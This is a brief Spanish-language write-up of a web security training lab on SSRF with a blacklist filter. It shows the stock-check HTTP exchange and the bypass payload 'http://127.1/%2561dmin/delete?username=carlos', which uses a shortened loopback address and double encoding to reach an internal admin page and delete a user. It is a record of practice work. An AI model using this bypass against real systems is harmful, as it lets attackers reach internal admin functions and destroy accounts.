## Lab: 
Lab: SSRF with blacklist-based input filter

# Objetivo y vulnerabilidad:
This lab has a stock check feature which fetches data from an internal system.
To solve the lab, change the stock check URL to access the admin interface at http://localhost/admin and delete the user carlos.
The developer has deployed two weak anti-SSRF defenses that you will need to bypass.

# Herramientas:
-Burpsuite
-Navegador
-Intercept
-repeater
-Intruder

## Paso a paso y Resultado
Primero que nada entramos al laboratorio, y vemos la opcion de ver detalles de cada uno de los productos de la tienda.
Luego podemos chequear el stock de uno, por ejemplo:

POST /product/stock HTTP/2
Host: 0a24008d0479fd4b81b620c30025003f.web-security-academy.net
Cookie: session=t7VhSVV4g3ME7yQXCW9MlACVddxOWVgA
Content-Length: 107
Sec-Ch-Ua-Platform: "Linux"
------------------
HTTP/2 200 OK
Content-Type: text/plain; charset=utf-8
X-Frame-Options: SAMEORIGIN
Content-Length: 3

768

- Si cambiamos StockApi para apuntar a localhost: http://127.0.0.1/ nos figura como bloqueado.
- Con un poco de ayuda, podemos probar stockApi=http://127.1/%2561dmin/delete?username=carlos
Que finalmente resuellve el ejercicio:

HTTP/2 302 Found
Location: /admin
Set-Cookie: session=Vbhiubr2iows1u1Kv9y7Y6iQnUsw2FFe; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Content-Length: 0

